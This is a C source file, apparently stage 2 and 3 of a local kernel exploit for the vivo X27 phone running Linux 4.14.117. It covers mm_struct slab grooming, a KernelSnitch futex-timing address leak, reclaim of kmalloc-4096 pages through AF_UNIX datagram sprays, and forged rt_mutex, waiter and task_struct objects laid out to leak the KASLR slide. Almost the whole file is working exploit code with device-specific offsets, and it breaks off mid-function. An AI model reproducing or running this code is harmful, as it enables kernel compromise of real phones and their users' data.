/* x27_reclaim.c — vivo X27 (4.14.117) stage 2:
 *   mm_struct slab page (leaked by KernelSnitch) -> controlled kmalloc-4096
 *   page S via 3712-byte AF_UNIX SOCK_DGRAM skb payloads.
 *
 * Why this shape (static evidence on this vmlinux):
 *   - mm_cachep: "mm_struct", 0x370, SLAB_HWCACHE_ALIGN -> stride 0x380,
 *     order-3 slab (0x8000) with 36 objects (proc_caches_init disasm).
 *   - X27 has NO /proc/slabinfo and /sys/kernel/slab is unreadable, so HLK's
 *     boundary/seed slabinfo groom is unavailable.  We use a statistical
 *     groom instead: fork (pre+post)*36 sleeper children so whole order-3
 *     slabs are ours, leak one child's mm with KernelSnitch, then kill+reap
 *     all sleepers -> empty slabs are discarded to buddy.
 *   - buddy free_list is LIFO on X27: free_one_page's add_to_free_list is
 *     list_add(&page->lru, &area->free_list[mt]) (disasm: head->next
 *     rewrite), and __rmqueue_smallest takes list_first_entry.  So the
 *     just-freed order-3 blocks sit at the head and are the first handed
 *     out to the next order-3 allocations.
 *   - kmalloc-4096 is order-3 with 8 objects per slab (size 4096,
 *     min_objects capped by slub_max_order=3).  X27's skb_shared_info is
 *     0x180 bytes (__alloc_skb: sub w25,w21,#0x180; the HLK 0x140 figure
 *     would push 3776 to SKB_DATA_ALIGN(0x1040)=0x1080 -> kmalloc-8192!).
 *     So the payload length must be 3712: SKB_DATA_ALIGN(3712+0x180)=4096
 *     == exactly one kmalloc-4096 object, our bytes at [0, 0xE80).
 *
 * The payload written here is only a placeholder (zero page + magic at
 * 0x300); the real fake-lock / fake-waiter layout comes in stage 3.
 *
 * Usage: x27_reclaim [--pre-slabs N] [--post-slabs N] [--burst-socks N]
 *                    [--spray-socks N] [--probe] [--no-spray]
 *                    [--threads N] [--scan N] [--repeats N]
 *                    [--leak-cpu N] [--parent-cpu N] [--brute-threads N]
 *                    [--sweep ...] [--batch N --batch-step N --batch-spread]
 *                    [--peek] [--drain-recheck] [--marker] [--hold]
 */
#include "x27_ks.h"
#include "target_x27.h"

#include <dirent.h>
#include <fcntl.h>
#include <signal.h>
#include <stdarg.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/un.h>
#include <sys/wait.h>

#define SPRAY_LEN       3712
#define RC_MAGIC_OFF    0x300
#define RC_MAGIC_VAL    0x5332583237583337ull /* "S2X27X3" */
#define RC_IDX_OFF      0x3F8  /* per-dgram send index (unused by stage3 layout) */
#define RC_MAX_PIDS     8192
#define RC_MAX_SOCKS    4096

static int g_pre_slabs = 16;
static int g_post_slabs = 3;
static int g_burst_socks = 256;
static int g_spray_socks = 64;
static int g_do_probe = 0;
static int g_do_spray = 1;
static int g_parent_cpu = 3;
static int g_max_dgrams = 1536;
static int g_probe_warm = 0;
static int g_do_peek = 0;
static int g_drain_recheck = 0;
static int g_marker = 0;
static int g_oracle = 0;
static int g_oracle_mode = 0;  /* 1: phprio=0 (skip setprio) 2: setprio early-exit 3: chain early-exit (waiter prio==task prio) */
static int g_trig_delay_ms = 0; /* delay in trigger thread after stamp before sched_setattr */
static int g_s3_waiter_cpu = 2; /* waiter thread T CPU (default 2) */
static int g_s3_drain_loops = 8; /* getpid drain loops before stamping */
static int g_verify_s = 0;      /* safe owner=0 probe: verify page S is ours before oracle */
static int g_keep_partial = 0;  /* ballast sleepers: keep >=14 partial mm slabs on node list */
static int g_batch_posts = 0;   /* --keep-partial wave2 variant: batch kill ballast+posts */
static int g_mem_dbg = 0;       /* print /proc/meminfo MemFree/Slab at reclaim milestones */
static int g_frozen_s = 0;      /* --frozen-s: 36-fill frozen-S + 14-seed drain discard */
static pid_t *g_bpids = NULL;
static int g_bn = 0;
static int g_hold = 0;
static int g_leak_cpu_set = 0;
static int g_prefill = 1024;   /* pre-wave1 dgrams to drain kmalloc-4096 */
static int g_topup = 64;       /* post-wave1 dgrams to re-drain before wave2 */
static uint64_t g_t0;

/* ---- cheap mm-page oracle (helper process) ----------------------------
 * KernelSnitch pile = N futex waiters that fill one global hash bucket;
 * any futex_wake whose key hashes to that bucket walks the whole waiter
 * list and is slow.  A helper process H leaks its own mm once at startup
 * (ks_worker in H); then for a candidate mm address M_cand it can compute
 * a mapped address A in H's own mm with
 *     ks_hash(M_H, A) == ks_hash(M_cand, P_child)
 * and measure futex_wake(A).  Slow => the target child's pile bucket equals
 * that candidate's bucket => the child's mm is at M_cand.
 * Two independent pile addresses (P1/P2) remove hash-collision false hits.
 * H does all 2048-thread work so the parent's fork() stays cheap.
 * --------------------------------------------------------------------- */
#define O_PILE_VA1      0x6000000000ull
#define O_PILE_VA2      0x6000001000ull

struct oshm { volatile int ready, done, made; };
struct hshm {
    volatile int ready;
    volatile uint64_t mm;
    volatile int model_ok;
    volatile int selftest;
    volatile int st_hit, st_j, st_made, st_j1, st_j2;
    volatile uint64_t st_fast, st_max1, st_max2, st_self1, st_self2;
    volatile uint64_t st_dbg1, st_dbg2, st_dbg3, st_dbg4;
    volatile int req, resp;
    volatile uint64_t S;
    volatile int hit, hit_j;
    volatile uint64_t fast, max1, max2;
};
static struct hshm *g_h;
static int g_sweep = 0, g_sweep_rounds = 40, g_sweep_step = 18, g_sweep_jump = 400;
static int g_oracle_threads = 1024, g_oracle_selftest = 0, g_helper_only = 0;

static uint64_t g_hmm, g_hpage; /* helper-local: H's mm and a mapped page */
static volatile int g_o_quit, g_o_ready;

static void *o_waiter(void *arg) {
    uint32_t *p = arg;
    __atomic_add_fetch(&g_o_ready, 1, __ATOMIC_RELEASE);
    while (!g_o_quit) futex_wake(p, FUTEX_WAIT_PRIVATE, 0);
    return NULL;
}

static int pile_build(uint32_t *a1, uint32_t *a2, int nthreads, pthread_t *tids) {
    g_o_quit = 0;
    __atomic_store_n(&g_o_ready, 0, __ATOMIC_RELEASE);
    pthread_attr_t attr;
    pthread_attr_init(&attr);
    pthread_attr_setstacksize(&attr, 32768);
    int made = 0, half = nthreads / 2;
    for (; made < nthreads; made++)
        if (pthread_create(&tids[made], &attr, o_waiter,
                           (void *)(made < half ? a1 : a2))) break;
    pthread_attr_destroy(&attr);
    while (__atomic_load_n(&g_o_ready, __ATOMIC_ACQUIRE) != (unsigned)made)
        sched_yield();
    return made;
}

static void pile_teardown(uint32_t *a1, uint32_t *a2, pthread_t *tids, int made) {
    g_o_quit = 1;
    futex_wake(a1, FUTEX_WAKE_PRIVATE, 0x7fffffff);
    futex_wake(a2, FUTEX_WAKE_PRIVATE, 0x7fffffff);
    for (int i = 0; i < made; i++) pthread_join(tids[i], NULL);
}

static pid_t oracle_spawn(struct oshm *sh, int nthreads) {
    pid_t p = fork();
    if (p != 0) return p;
    prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
    if (getppid() == 1) _exit(0);
    pin_cpu(g_parent_cpu);
    uint32_t *a1 = mmap((void *)O_PILE_VA1, 4096, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    uint32_t *a2 = mmap((void *)O_PILE_VA2, 4096, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (a1 == MAP_FAILED || a2 == MAP_FAILED) _exit(1);
    *a1 = 0; *a2 = 0;
    pthread_t *tids = calloc((size_t)nthreads, sizeof(*tids));
    int made = pile_build(a1, a2, nthreads, tids);
    usleep(80000);
    sh->made = made;
    __atomic_store_n(&sh->ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&sh->done, __ATOMIC_ACQUIRE)) usleep(1000);
    pile_teardown(a1, a2, tids, made);
    /* keep the mm alive so this process stays a regular sleeper */
    for (;;) pause();
}

#define O_BUCKETS       2048
static uint64_t g_baddr[O_BUCKETS];
static uint8_t g_bhave[O_BUCKETS];

/* Precompute one mapped, 4-byte-aligned address in H's mm for every futex
 * hash bucket.  get_futex_key() rejects unaligned uaddr with -EINVAL, and a
 * single page only offers 1024 aligned offsets, so we sweep several pages. */
static void oracle_build_table(void) {
    memset(g_bhave, 0, sizeof g_bhave);
    uint64_t base = (uint64_t)(uintptr_t)g_arena;
    int found = 0;
    for (int p = 1; p <= 256 && found < O_BUCKETS; p++) {
        uint64_t pg = base + (uint64_t)p * 4096;
        g_arena[(size_t)p * 4096] = 1; /* touch page */
        for (uint64_t off = 0; off < 4096; off += 4) {
            uint64_t a = pg + off;
            uint32_t b = ks_hash(g_hmm, a) & HASH_MASK;
            if (!g_bhave[b]) { g_bhave[b] = 1; g_baddr[b] = a; found++; }
        }
    }
}

static uint64_t oracle_find(uint64_t bucket) {
    uint32_t b = (uint32_t)bucket & HASH_MASK;
    return g_bhave[b] ? g_baddr[b] : 0;
}

/* runs inside H: is the pile-holding child's mm inside page S? */
static int oracle_measure_core(uint64_t S, int *hit_j, uint64_t *fast_ns,
                               uint64_t *out_max1, uint64_t *out_max2) {
    uint64_t A1[MM_OBJS], A2[MM_OBJS];
    uint32_t B1[MM_OBJS], B2[MM_OBJS];
    *hit_j = -1;
    for (unsigned j = 0; j < MM_OBJS; j++) {
        uint64_t cand = S + (uint64_t)j * MM_STRIDE;
        B1[j] = ks_hash(cand, O_PILE_VA1);
        B2[j] = ks_hash(cand, O_PILE_VA2);
        A1[j] = oracle_find(B1[j]);
        A2[j] = oracle_find(B2[j]);
    }
    uint64_t tf = ~0ull;
    int nb = 0;
    for (uint32_t b = 0; b < O_BUCKETS && nb < 6; b++) {
        if (!g_bhave[b]) continue;
        int clash = 0;
        for (unsigned j = 0; j < MM_OBJS; j++)
            if (B1[j] == b || B2[j] == b) { clash = 1; break; }
        if (clash) continue;
        uint64_t v = ks_measure((uint32_t *)g_baddr[b]);
        if (v < tf) tf = v;
        nb++;
    }
    if (tf == ~0ull) tf = 1000;
    *fast_ns = tf;
    uint64_t thr = tf * 3 + 1500;
    uint64_t max1 = 0, max2 = 0;
    int hit = 0;
    for (unsigned j = 0; j < MM_OBJS; j++) {
        if (!A1[j] || !A2[j]) continue;
        uint64_t m1 = ks_measure((uint32_t *)A1[j]);
        uint64_t m2 = ks_measure((uint32_t *)A2[j]);
        if (m1 > max1) max1 = m1;
        if (m2 > max2) max2 = m2;
        if (m1 > thr && m2 > thr) { hit = 1; *hit_j = (int)j; }
    }
    *out_max1 = max1;
    *out_max2 = max2;
    return hit;
}

static void helper_main(struct hshm *h) {
    prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
    if (getppid() == 1) _exit(0);
    pin_cpu(g_cpu);
    struct ks_out lo;
    int ok = 0;
    for (int attempt = 0; attempt < 5 && !ok; attempt++) {
        memset(&lo, 0, sizeof lo);
        ks_worker(&lo);
        g_quit = 1;
        if (g_pile) futex_wake(g_pile, FUTEX_WAKE_PRIVATE, 0x7fffffff);
        usleep(250000);
        if (lo.mm && lo.model_ok == 1) ok = 1;
        else printf("[rc] helper leak attempt %d rejected, retrying\n", attempt);
        fflush(stdout);
    }
    g_hmm = lo.mm;
    if (g_arena) {
        g_hpage = ((uint64_t)(uintptr_t)g_arena) + 4096;
        g_arena[4096] = 1;
        oracle_build_table();
    }
    h->mm = lo.mm;
    h->model_ok = lo.model_ok;
    if (lo.mm && lo.model_ok == 1 && h->selftest) {
        uint32_t *a1 = mmap((void *)O_PILE_VA1, 4096, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
        uint32_t *a2 = mmap((void *)O_PILE_VA2, 4096, PROT_READ | PROT_WRITE,
                            MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
        if (a1 != MAP_FAILED && a2 != MAP_FAILED) {
            *a1 = 0; *a2 = 0;
            pthread_t *tids = calloc((size_t)g_oracle_threads, sizeof(*tids));
            int made = pile_build(a1, a2, g_oracle_threads, tids);
            usleep(80000);
            int hj = -1;
            uint64_t tf = 0, m1 = 0, m2 = 0;
            uint64_t s1 = ks_measure(a1), s2 = ks_measure(a2);
            /* direct: measure the bucket-colliding address for the true j */
            uint64_t S_self = g_hmm & ~(SLAB_BYTES - 1);
            unsigned tj = (unsigned)((g_hmm & (SLAB_BYTES - 1)) / MM_STRIDE);
            uint32_t tb1 = ks_hash(g_hmm, O_PILE_VA1), tb2 = ks_hash(g_hmm, O_PILE_VA2);
            uint32_t cb1 = ks_hash(S_self + tj * MM_STRIDE, O_PILE_VA1);
            uint32_t cb2 = ks_hash(S_self + tj * MM_STRIDE, O_PILE_VA2);
            uint64_t da1 = oracle_find(tb1), da2 = oracle_find(tb2);
            uint64_t d1 = da1 ? ks_measure((uint32_t *)da1) : 0;
            uint64_t d2 = da2 ? ks_measure((uint32_t *)da2) : 0;
            h->st_dbg1 = d1; h->st_dbg2 = d2;
            h->st_dbg3 = (cb1 == tb1) ? 1 : 0;
            h->st_dbg4 = (cb2 == tb2) ? 1 : 0;
            int hit = oracle_measure_core(S_self, &hj, &tf, &m1, &m2);
            h->st_hit = hit; h->st_j = hj; h->st_fast = tf;
            h->st_max1 = m1; h->st_max2 = m2;
            h->st_made = made; h->st_self1 = s1; h->st_self2 = s2;
            h->st_j1 = (int)tj; h->st_j2 = (int)(da1 ? (da1 - g_hpage) : -1);
            pile_teardown(a1, a2, tids, made);
            free(tids);
        }
    }
    __atomic_store_n(&h->ready, 1, __ATOMIC_RELEASE);
    int last = 0;
    for (;;) {
        int r = __atomic_load_n(&h->req, __ATOMIC_ACQUIRE);
        if (r == last) { usleep(300); continue; }
        last = r;
        int hj = -1;
        uint64_t tf = 0, m1 = 0, m2 = 0;
        int hit = oracle_measure_core(h->S, &hj, &tf, &m1, &m2);
        h->hit = hit; h->hit_j = hj; h->fast = tf; h->max1 = m1; h->max2 = m2;
        __atomic_store_n(&h->resp, r, __ATOMIC_RELEASE);
    }
}

static int helper_oracle(uint64_t S, int *hit_j, uint64_t *fast,
                         uint64_t *m1, uint64_t *m2) {
    g_h->S = S;
    __atomic_thread_fence(__ATOMIC_RELEASE);
    int r = g_h->req + 1;
    __atomic_store_n(&g_h->req, r, __ATOMIC_RELEASE);
    while (__atomic_load_n(&g_h->resp, __ATOMIC_ACQUIRE) != r) usleep(200);
    *hit_j = g_h->hit_j; *fast = g_h->fast; *m1 = g_h->max1; *m2 = g_h->max2;
    return g_h->hit;
}

/* ---- batch probe: grab S as an mm slab within ~1s of wave2 -----------
 * Fork N probe children right after wave2/spray; they consume N mm_structs
 * in fork order, so S (36 consecutive objects) is grabbed by one of them
 * before system order-3 churn can steal it from buddy.  Each probed child
 * builds its pile on demand, then H checks whether its mm lies in S.
 * --------------------------------------------------------------------- */
struct pshm { volatile int cmd, ready, done, made, cpu; };
static int g_batch = 0, g_batch_step = 12, g_batch_spread = 0;

static int get_online_cpus(int *cpus, int max) {
    FILE *f = fopen("/sys/devices/system/cpu/online", "r");
    int n = 0, raw[32], nraw = 0;
    if (f) {
        char buf[128] = {0};
        if (fgets(buf, sizeof buf, f)) {
            char *p = buf;
            while (*p && nraw < 32) {
                int a = 0, b = 0;
                if (sscanf(p, "%d-%d", &a, &b) == 2) {
                    for (int c = a; c <= b && nraw < 32; c++) raw[nraw++] = c;
                } else if (sscanf(p, "%d", &a) == 1) {
                    raw[nraw++] = a;
                } else break;
                p = strchr(p, ',');
                if (!p) break;
                p++;
            }
        }
        fclose(f);
    }
    /* sysfs can list CPUs that are actually unusable (X27: online=0-5 but
     * sched_setaffinity(4/5) -> EINVAL, nproc=4).  Keep only usable ones. */
    for (int i = 0; i < nraw && n < max; i++) {
        cpu_set_t s;
        CPU_ZERO(&s);
        CPU_SET(raw[i], &s);
        if (sched_setaffinity(0, sizeof s, &s) == 0) cpus[n++] = raw[i];
    }
    if (!n) { for (int i = 0; i < max; i++) cpus[i] = i; n = max; }
    pin_cpu(g_parent_cpu);
    return n;
}
static int g_probe_idx;

static volatile int g_probe_go;
static void probe_sig(int sig) { (void)sig; g_probe_go = 1; }

static void probe_child(struct pshm *sh) {
    prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
    if (getppid() == 1) _exit(0);
    pin_cpu(sh->cpu);
    struct sigaction sa;
    memset(&sa, 0, sizeof sa);
    sa.sa_handler = probe_sig;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGUSR1, &sa, NULL);
    while (!g_probe_go) pause();
    uint32_t *a1 = mmap((void *)O_PILE_VA1, 4096, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    uint32_t *a2 = mmap((void *)O_PILE_VA2, 4096, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
    if (a1 == MAP_FAILED || a2 == MAP_FAILED) _exit(1);
    *a1 = 0; *a2 = 0;
    pthread_t *tids = calloc((size_t)g_oracle_threads, sizeof(*tids));
    int made = pile_build(a1, a2, g_oracle_threads, tids);
    usleep(60000);
    sh->made = made;
    __atomic_store_n(&sh->ready, 1, __ATOMIC_RELEASE);
    while (!__atomic_load_n(&sh->done, __ATOMIC_ACQUIRE)) usleep(1000);
    pile_teardown(a1, a2, tids, made);
    _exit(0);
}

static int g_bv[RC_MAX_SOCKS][2]; /* burst: exactly 1 dgram each */
static int g_sv[RC_MAX_SOCKS][2]; /* spray: many dgrams each */
static int g_burst_sent, g_spray_sent;

static uint64_t now_ms(void) {
    struct timespec t;
    clock_gettime(CLOCK_MONOTONIC, &t);
    return (uint64_t)t.tv_sec * 1000ull + (uint64_t)t.tv_nsec / 1000000ull;
}

static pid_t fork_sleeper_cpu(int cpu) {
    pid_t p = fork();
    if (p == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (getppid() == 1) _exit(0);
        pin_cpu(cpu); /* exit/free mm on this CPU */
        for (;;) pause();
    }
    return p;
}
static pid_t fork_sleeper(void) { return fork_sleeper_cpu(g_parent_cpu); }

/* poll-reap while staying runnable on the parent CPU (blocking waitpid lets
 * other tasks run on that CPU and can steal the frozen slab from its
 * per-CPU partial list). */
static void waitpid_spin(pid_t p) {
    if (p <= 0) return;
    while (waitpid(p, NULL, WNOHANG) == 0) sched_yield();
}

/* Sequential kill+reap in fork order: children in the same mm slab are
 * consecutive fork indices, so this frees slabs one at a time (first free
 * freezes the slab onto this CPU's cpu_partial list; a drain at pobjects>13
 * moves S's slab to the node partial list while it still has inuse objects). */
static void kill_reap_seq(pid_t *ps, int n) {
    for (int i = 0; i < n; i++) {
        if (ps[i] <= 0) continue;
        kill(ps[i], SIGKILL);
        waitpid(ps[i], NULL, 0);
        ps[i] = -1;
    }
}
static void kill_reap_all(pid_t *ps, int n) {
    for (int i = 0; i < n; i++)
        if (ps[i] > 0) kill(ps[i], SIGKILL);
    for (int i = 0; i < n; i++)
        if (ps[i] > 0) { waitpid(ps[i], NULL, 0); ps[i] = -1; }
}

/* ===================== stage 3: page-S fake object + stamp/trigger =====================
 * X27 (4.14.117, no DEBUG_RT_MUTEXES / DEBUG_SPINLOCK):
 *   struct rt_mutex @ L:  +0x00 wait_lock (qspinlock, 0=unlocked)
 *                         +0x08 waiters.rb_root.rb_node
 *                         +0x10 waiters.rb_leftmost
 *                         +0x18 owner
 *   struct rt_mutex_waiter @ P (placeholder, also an rb_node):
 *     +0x00 tree.__rb_parent_color (P|1 black)  +0x08 rb_right  +0x10 rb_left
 *     +0x30 task  +0x38 lock (=L)  +0x40 prio (=0)  +0x48 deadline
 *   Kernel stack waiter W (MCAST copy W=E-0x210, waiter=E-0x190 -> offset 0x80):
 *     stamped pc/right/left/task/lock/prio(139).
 * Trigger: T (waiter thread) is PI-boosted to 120 by F blocked on chain; W->prio=139
 * != T->prio=120 -> rt_mutex_adjust_pi -> chain -> trylock(fake lock) -> requeue path
 * (w28=1) -> rb_erase_cached(W, L+8) with stamped pc/right/left, then re-insert W
 * under ph: ph->rb_right = W (visible in page S via MSG_PEEK).  L->owner==0 so the
 * chain then unlocks and returns without touching L->waiters.leftmost.
 * ------------------------------------------------------------------------------------ */
#define S3_LOCK0            0x500u
#define S3_PH_OFF           0x30u
#define S3_P_OFF            0x200u
#define S3_WAITER_IN_STAMP  0x80u

struct sched_attr_min {
    uint32_t size;
    uint32_t sched_policy;
    uint64_t sched_flags;
    int32_t sched_nice;
    uint32_t sched_priority;
    uint64_t sched_runtime, sched_deadline, sched_period;
};

static uint32_t g_s3_wait, g_s3_target, g_s3_chain;
static volatile int g_s3_t_tid, g_s3_t_ready, g_s3_f_started, g_s3_t_waiting;
static volatile int g_s3_stamped, g_s3_trig_done, g_s3_trig_ret, g_s3_trig_errno;
static volatile int g_s3_wait_ret, g_s3_wait_errno;
static uint64_t g_s3_stamp[0x108 / 8] __attribute__((aligned(16)));
static uint64_t g_s3_lock_addr, g_s3_pc, g_s3_right, g_s3_left, g_s3_task;
static volatile int g_s3_prio = 139;
static int g_s3_s0 = -1;
/* Round state: probe round uses (wait,target,chain); oracle round uses the
 * *_2 words so leftover probe threads (parked waiter / blocked owner on the
 * probe chain futex) never alias the oracle futexes. */
static uint32_t g_s3_wait2, g_s3_target2, g_s3_chain2;
static volatile int g_s3_park = 0; /* waiter parks in pause() once probe verified */
static uint32_t *g_s3_pwait = &g_s3_wait;
static uint32_t *g_s3_ptarget = &g_s3_target;
static uint32_t *g_s3_pchain = &g_s3_chain;

static void s3_reset_round(uint32_t *w, uint32_t *t, uint32_t *c) {
    g_s3_pwait = w; g_s3_ptarget = t; g_s3_pchain = c;
    *w = 0; *t = 0; *c = 0;
    g_s3_t_tid = -1;
    g_s3_t_ready = 0; g_s3_f_started = 0; g_s3_t_waiting = 0;
    g_s3_stamped = 0; g_s3_trig_done = 0; g_s3_trig_ret = 0; g_s3_trig_errno = 0;
    g_s3_wait_ret = 0; g_s3_wait_errno = 0;
    g_s3_park = 0;
}

static void s3_put_lock(uint8_t *pg, uint64_t S, uint32_t lo, uint64_t owner, uint32_t phprio) {
    uint64_t lock = S + lo, ph = lock + S3_PH_OFF;
    *(uint32_t *)(pg + lo + 0x00) = 0;          /* wait_lock (qspinlock unlocked) */
    *(uint64_t *)(pg + lo + 0x08) = ph;         /* waiters.rb_root.rb_node */
    *(uint64_t *)(pg + lo + 0x10) = ph;         /* waiters.rb_leftmost */
    *(uint64_t *)(pg + lo + 0x18) = owner;      /* rt_mutex owner */
    *(uint64_t *)(pg + lo + S3_PH_OFF + 0x00) = ph | 1;   /* ph black */
    *(uint64_t *)(pg + lo + S3_PH_OFF + 0x08) = 0;        /* ph->rb_right */
    *(uint64_t *)(pg + lo + S3_PH_OFF + 0x10) = 0;        /* ph->rb_left */
    *(uint64_t *)(pg + lo + S3_PH_OFF + 0x38) = lock;     /* ph->lock */
    *(uint32_t *)(pg + lo + S3_PH_OFF + 0x40) = phprio;   /* ph->prio */
}

static void s3_build_payload(uint8_t *pg, uint64_t S) {
    memset(pg, 0, SPRAY_LEN);
    *(uint64_t *)(pg + RC_MAGIC_OFF) = RC_MAGIC_VAL;
    *(uint64_t *)(pg + RC_MAGIC_OFF + 8) = S;
    *(uint32_t *)(pg + RC_IDX_OFF) = 0xffffffffu;
    s3_put_lock(pg, S, S3_LOCK0, 0, 0);
}

/* ------------------------------------------------------------------------
 * Stage 3 oracle (KASLR slide leak, X27 has no DEBUG_SPINLOCK/DEBUG_RT_MUTEXES)
 *
 *   The fake lock's owner is a FAKE task_struct P = S + 0x000 inside our own
 *   dgram page, so the walker never has to know a real task_struct address:
 *
 *   rt_mutex_adjust_prio_chain(T, chwalk=0, orig_lock=0, next_lock=OLOCK,
 *                              orig_waiter=0, top_task=T)
 *     requeue W (prio := T->prio = 120) into OLOCK waiters with placeholder
 *     ph->prio = 200 -> W becomes leftmost/top waiter
 *     owner = OLOCK->owner = P (>1)
 *       -> get_task_struct(P) (P+0x60 usage 1->2)
 *       -> _raw_spin_lock(P+0x8f4) (fake pi_lock in S)
 *       -> waiter(W) == top(W)  => +0x828 branch
 *          dequeue_prerequeue_top: [ph+0x18]==ph+0x18 (RB_CLEAR_NODE) -> skip
 *          enqueue W into P->pi_waiters (P+0x900=0 empty -> W+0x18)
 *          A = pi_waiters.leftmost->task = W->task  (stamped = S + 0x600)
 *          rt_mutex_setprio(P, A):
 *            w25 = min(P->normal_prio=120, A->prio=50 [S+0x6a0]) = 50 (RT)
 *            P->on_rq = 3 (not 0/1/2: skips enqueue path, skips switched_to_rt)
 *            P->cpu = 0 -> rq0 lock, update_rq_clock
 *            P->pi_top_task = A; P->sched_class = rt_sched_class (WRITE!);
 *            P->prio = 50
 *            old class = P->sched_class before = S+0xC00 (dummy in S);
 *            [old+0x90] == 0 -> skip switched_from; call
 *            rt_sched_class->switched_to = switched_to_rt(rq, P) which
 *            returns immediately because P->on_rq (3) != 1.
 *          chain: P->pi_blocked_on == 0 -> next_lock = NULL -> unlock & ret 0
 *   Read page S back with MSG_PEEK: P+0xb0 = rt_sched_class + slide.
 *   Also leaks W: OLOCK->waiters.rb_leftmost (lock+0x10) and ph->rb_left.
 * ------------------------------------------------------------------------ */
#define S3O_OWNER_OFF   0x000u  /* fake task_struct P (rt_mutex owner) */
#define S3O_A_OFF       0x600u  /* fake pi_task A; A->prio @ A + 0xa0 */
#define S3O_APRIO       50u     /* 0..99 => rt_sched_class */
#define S3O_OLOCK_OFF   0xA00u  /* oracle rt_mutex (owner = P) */
#define S3O_PH_OFF      0x30u   /* ph = OLOCK + 0x30, prio 200 */
#define S3O_PHPRIO      200u
#define S3O_OLDCLS_OFF  0xC00u  /* dummy old sched_class; [old+0x90]==0 */

static void s3o_build_payload(uint8_t *pg, uint64_t S) {
    uint32_t phprio = S3O_PHPRIO;
    if (g_oracle_mode == 1) phprio = 0;  /* top stays ph -> no setprio */
    memset(pg, 0, SPRAY_LEN);
    *(uint64_t *)(pg + RC_MAGIC_OFF) = RC_MAGIC_VAL;
    *(uint64_t *)(pg + RC_MAGIC_OFF + 8) = S;
    *(uint32_t *)(pg + RC_IDX_OFF) = 0xffffffffu;
    /* fake task P at S+0 */
    *(uint32_t *)(pg + S3O_OWNER_OFF + X27_TASK_USAGE_OFF) = 1;    /* refcount 1->2->1 */
    *(uint32_t *)(pg + S3O_OWNER_OFF + X27_TASK_CPU_OFF) = 0;      /* cpu 0 */
    *(uint32_t *)(pg + S3O_OWNER_OFF + X27_TASK_ON_RQ_OFF) = 3;    /* not 0/1/2 */
    *(uint32_t *)(pg + S3O_OWNER_OFF + X27_TASK_PRIO_OFF) = 120;   /* old prio */
    *(uint32_t *)(pg + S3O_OWNER_OFF + X27_TASK_NORMAL_PRIO_OFF) = 120;
    *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_SCHED_CLASS_OFF) = S + S3O_OLDCLS_OFF;
    *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_PI_LOCK_OFF) = 0;
    *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_PI_WAITERS_OFF) = 0;
    *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_PI_WAITERS_LM_OFF) = 0;
    *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_PI_TOP_TASK_OFF) = 0;
    *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_PI_BLOCKED_ON_OFF) = 0;
    /* A = S+0x600: A->prio (A+0xa0) = 50 */
    *(uint32_t *)(pg + S3O_A_OFF + X27_TASK_PRIO_OFF) = S3O_APRIO;
    if (g_oracle_mode == 2) {
        /* make rt_mutex_setprio early-return (pi_top_task==A && prio==min) */
        *(uint32_t *)(pg + S3O_OWNER_OFF + X27_TASK_PRIO_OFF) = S3O_APRIO;
        *(uint64_t *)(pg + S3O_OWNER_OFF + X27_TASK_PI_TOP_TASK_OFF) = S + S3O_A_OFF;
    }
    /* old sched_class dummy: [S+0xC00+0x90] == 0 (memset) */
    /* safe probe lock (owner=0) so a marker-style chain can confirm page S
     * is our dgram before any owner>1 path/struct deref is attempted */
    if (g_verify_s)
        s3_put_lock(pg, S, S3_LOCK0, 0, 0);
    /* oracle lock: owner = P = S, ph->prio = 200 */
    s3_put_lock(pg, S, S3O_OLOCK_OFF, S + S3O_OWNER_OFF, phprio);
    /* ph->pi_tree_entry.__rb_parent_color = &ph->pi_tree_entry (RB_CLEAR_NODE):
     * chain +0x828 dequeue_prerequeue_top then skips rb_erase_cached. */
    uint64_t ph = S + S3O_OLOCK_OFF + S3O_PH_OFF;
    *(uint64_t *)(pg + S3O_OLOCK_OFF + S3O_PH_OFF + 0x18) = ph + 0x18;
}

static long futex6(uint32_t *uaddr, int op, uint32_t val, void *timeout,
                   uint32_t *uaddr2, uint32_t val3) {
    return syscall(__NR_futex, uaddr, op, val, timeout, uaddr2, val3);
}
static void s3_touch_fpu(void) {
    volatile double fp = 1.0;
    fp = fp * 3.141592653589793 + 0.577215664901532;
    (void)fp;
}
static inline void s3_cpu_relax(void) {
#if defined(__aarch64__)
    asm volatile("yield" ::: "memory");
#else
    asm volatile("pause" ::: "memory");
#endif
}
static void s3_block_signals(void) {
    sigset_t all;
    sigfillset(&all);
    pthread_sigmask(SIG_BLOCK, &all, NULL);
}
static void s3_build_stamp(uint64_t lock) {
    memset(g_s3_stamp, 0, sizeof g_s3_stamp);
    uint64_t *w = (uint64_t *)((char *)g_s3_stamp + S3_WAITER_IN_STAMP);
    w[0] = g_s3_pc;       /* tree.__rb_parent_color */
    w[1] = g_s3_right;    /* tree.rb_right */
    w[2] = g_s3_left;     /* tree.rb_left */
    w[0x30 / 8] = g_s3_task; /* task: owner-path pi_task source (A = W->task) */
    w[0x38 / 8] = lock;   /* lock */
    *(uint32_t *)((char *)w + 0x40) = (uint32_t)g_s3_prio;
}

static void *s3_waiter_fn(void *arg) {
    (void)arg;
